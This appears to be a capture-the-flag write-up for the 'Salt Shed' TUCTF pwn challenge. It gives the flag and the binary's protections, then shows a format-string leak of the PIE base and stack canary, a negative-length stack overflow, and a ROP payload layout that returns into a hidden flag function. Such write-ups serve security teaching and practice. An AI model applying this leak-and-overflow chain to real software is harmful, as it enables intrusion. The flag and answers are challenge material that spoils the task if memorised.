# Salt Shed — TUCTF 26 pwn

Flag:

```
TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_24705c4c}
```

## Binary facts

- `salt_shed`: 64-bit x86-64 ELF, PIE, dynamically linked, not stripped.
- Full RELRO (`BIND_NOW` + `GNU_RELRO`), NX stack, stack canary.
- `book` at PIE offset `0x4040`, 4 entries of `0x64` (100) bytes each:
  - `+0x00` name (32 bytes)
  - `+0x20` note (64 bytes)
  - `+0x60` in-use flag (int)
- `open_gate` at PIE offset `0x11c9` prints `getenv("SHED_FLAG")`, but is never called by `main`.

## Bugs

1. **Format string** — `show_board` calls `printf(entry->name)` with the truck name as the format string.
2. **Signed length check bypass** — `write_note` only rejects note lengths `> 0x40`; negative lengths pass.
   `read_note` loops until `i == length`, so a negative length never terminates by length and
   overflows the 64-byte stack buffer.

## Exploit

1. Create an order whose name is `%9$p.%29$p`.
2. Show the board:
   - `%9$p` = saved return address into `main` = `PIE base + 0x17eb`
   - `%29$p` = stack canary (remote stack layout; low byte is `0x00`)
3. Choose note (option 3), pick order `0`, set note length to `-1`.
4. Send the payload:

```
'A' * 72                  # fill buffer + gap up to canary
+ p64(canary)
+ 'B' * 8                 # gap
+ 'C' * 8                 # saved rbx
+ 'D' * 8                 # saved rbp
+ p64(base + 0x1016)      # ret gadget (fixes 16-byte alignment)
+ p64(base + 0x11c9)      # open_gate
```

`open_gate` then prints the flag and calls `_exit(0)`.

## Files

- `final_exploit.py` — working remote exploit (uses canary position 29)
- `exploit_remote_pos31.py` — first attempt using canary position 31 (wrong on remote libc)
- `exploit_local.py` — local test harness; sets `SHED_FLAG=TESTFLAG`
- `scan.py` — format-string stack position scanner
- `analysis.txt` — file/readelf/nm/rodata/disassembly output
- `remote_scan_output.txt` — remote leak scan results
- `successful_exploit_output.txt` — final run output
- `local_exploit_output.txt` — local validation output
- `flag.txt` — captured flag

Note: remote canary position differs from local because the remote libc/startup stack layout
differs; the scan found the canary at position 29 remotely.
